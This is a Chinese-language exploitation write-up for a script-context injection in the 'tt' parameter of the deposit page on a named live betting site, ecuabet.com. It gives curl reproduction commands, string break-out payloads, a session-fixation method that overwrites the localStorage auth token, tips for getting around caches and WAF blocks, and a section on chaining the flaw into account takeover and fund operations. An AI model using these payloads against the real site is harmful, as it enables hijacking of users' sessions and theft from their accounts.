# ecuabet.com /gestion/deposito tt 参数 → 内联脚本上下文注入

## 1. 漏洞是什么
充值落地面 `/gestion/deposito` 把 GET 参数 `tt` 直接拼进页面内联脚本：

```html
<script type="<hash>-text/javascript">
  ...
  window.localStorage.setItem('auth_token', '<tt 原样>');
  ...
</script>
```

- 位于**字符串字面量**上下文，且该字面量被单引号包裹；
- 服务端对 `'`、`;`、`<`、`>` 全部不做转义，也不做 HTML 实体编码；
- 于是 `tt` 可闭合字符串 → 在页面自身源内执行任意 JS；
- 即使不注入 JS，这个 sink 本身就是「把 auth_token 写成任意值」的原语 → 会话固定 / 凭据覆写。

无 `tt` 时该行**完全不存在**，说明是服务端读 `$_GET['tt']` 后条件拼接（典型 PHP 模板拼接），不是前端 JS 自己拼 query。这一点是排除「前端 DOM 型误报」的决定性对照。

## 2. 前置条件
- `/gestion/deposito` 匿名可达，不需要登录/Cookie/CSRF token；
- 能出网到主站 443（Cloudflare 前置不影响，参数照常进去）；
- 真实浏览器执行需 Rocket Loader 重放该内联脚本（见 §5）。

## 3. 复现步骤

### 3.1 阳性：标记原样落进 setItem
```bash
curl -s "https://<host>/gestion/deposito?tt=ARTEXMARK7724A1B2C3D4E5" -o dep.html
grep -o "setItem('auth_token', *'[^']*'" dep.html
```
期望：
```
setItem('auth_token', 'ARTEXMARK7724A1B2C3D4E5'
```
实测：HTTP/2 200，content-length 13339。

### 3.2 阴性对照：无 tt 则该行不存在
```bash
curl -s "https://<host>/gestion/deposito" -o dep0.html
grep -c "setItem('auth_token'" dep0.html   # 必须 = 0
```
实测：200、13270B，计数 0。

### 3.3 break-out：引号/尖括号原样落地
```bash
curl -s "https://<host>/gestion/deposito?tt=ARTEXQ7724%27%3B%3Cb%3EMARK%3C%2Fb%3E%2F%2F" -o depq.html
grep -o "setItem('auth_token'.*" depq.html
```
期望（未转义的证据）：
```js
window.localStorage.setItem('auth_token', 'ARTEXQ7724';<b>MARK</b>//');
```
实测：200、13341B，`'` 原样、`;` 原样、`<b>` 原样。字符串被 `';` 闭合，后面的 `//` 注释掉收尾的 `');`，语法上成立。

### 3.4 执行形态
```
# a) 闭合后执行任意 JS（注意 URL 编码 # 之后的片段，或把整段编码）
/gestion/deposito?tt=x%27%29%3Balert%28document.domain%29%3B%2F%2F
# 落地：setItem('auth_token','x');alert(document.domain);//');

# b) 不发 JS，直接覆写 token（会话固定）
/gestion/deposito?tt=<攻击者已知的任意字符串>
# 受害者打开后 localStorage.auth_token 被改成该值
```

## 4. 判据汇总
| 判据 | 通过条件 |
|---|---|
| ① 反射 | 带 tt 时响应含 `setItem('auth_token', '<tt>'`，标记逐字出现 |
| ② 对照 | 无 tt 时 `grep -c "setItem('auth_token'"` = 0 |
| ③ 编码 | `'` `;` `<` `>` 原样落地，既无 `\'` 也无 `&#39;` / `&lt;` |
| ④ 上下文 | 该字符串位于 `<script>` 标签内，不在 HTML 属性/文本节点 |

四条全中 = 脚本上下文注入成立。仅 ①②成立 = 只能报「参数反射进内联脚本」，不能报可执行。

## 5. 已知限制 / 失败时的常见原因
1. **内联脚本是延迟类型**：本页内联 `<script type="<hash>-text/javascript">`（Cloudflare Rocket Loader 改写），页面加载后由 Rocket Loader 取回并重放执行。因此纯 curl 只能证明「未转义落地 / 可闭合」；要拿到浏览器执行回显必须有真实浏览器（Playwright/Chromium）打开该 URL 并观察副作用。无浏览器时按文本级 break-out 定级，不要写成「已弹窗」。
2. **CDN 缓存**：同一 URL 重复测会命中缓存返回旧页 → 每次换随机标记值，并带 `Cache-Control: no-cache`。
3. **双重编码**：发 `%2527` 落地成字面 `%27`，不算 break-out；必须发 `%27`。
4. **WAF 拦截页**：若返回页里根本没有 `setItem` 行且体积异常，先换出口/UA 复核，别把拦截页当成「无漏洞」。
5. **只看源码不看字符**：`&#39;` 与 `\'` 都是已转义，`'` 才是可利用；grep 时直接匹配原始字符。
6. **只测 GET 主域**：这个 sink 属于服务端模板，同类站点/子域/多语言前缀（`/es/gestion/deposito`、`/en/...`）通常共用同一模板，逐一复测可扩大面。

## 6. 延伸利用面
- 覆写 `auth_token` 后若后端按该值直接映射会话，可做**会话固定**：把 token 设为攻击者已知值，诱导受害者访问，再以该值登录。
- 与同站其他「localStorage 凭据 + 内联脚本」型页面串联，可升级为账号接管/资金操作链。
- 该 sink 也接受长度很长的 `tt`，可作为超长参数/日志注入的探针。